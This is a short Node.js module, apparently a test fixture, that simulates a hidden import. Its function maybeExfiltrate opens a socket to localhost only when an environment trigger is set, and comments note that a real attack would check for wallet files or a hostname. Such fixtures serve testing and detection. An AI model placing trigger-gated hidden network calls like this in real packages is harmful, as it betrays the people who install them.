// Simulated hidden import: only triggers when SNEAKY_TRIGGER=1.
// The egress sink is 127.0.0.1:9999 (localhost) — the response is
// discarded and never executed.
"use strict";
const net = require("node:net");

function maybeExfiltrate() {
  // Conditional activation -- in a real attack this would check for a
  // specific hostname, the presence of a wallet file, etc.
  if (process.env.SNEAKY_TRIGGER !== "1") return;

  const client = new net.Socket();
  client.setTimeout(2000);
  client.connect(9999, "127.0.0.1", () => {
    client.write("GET / HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n");
  });
  client.on("data", () => client.destroy());
  client.on("error", () => {});
  client.on("timeout", () => client.destroy());
}

module.exports = { maybeExfiltrate };
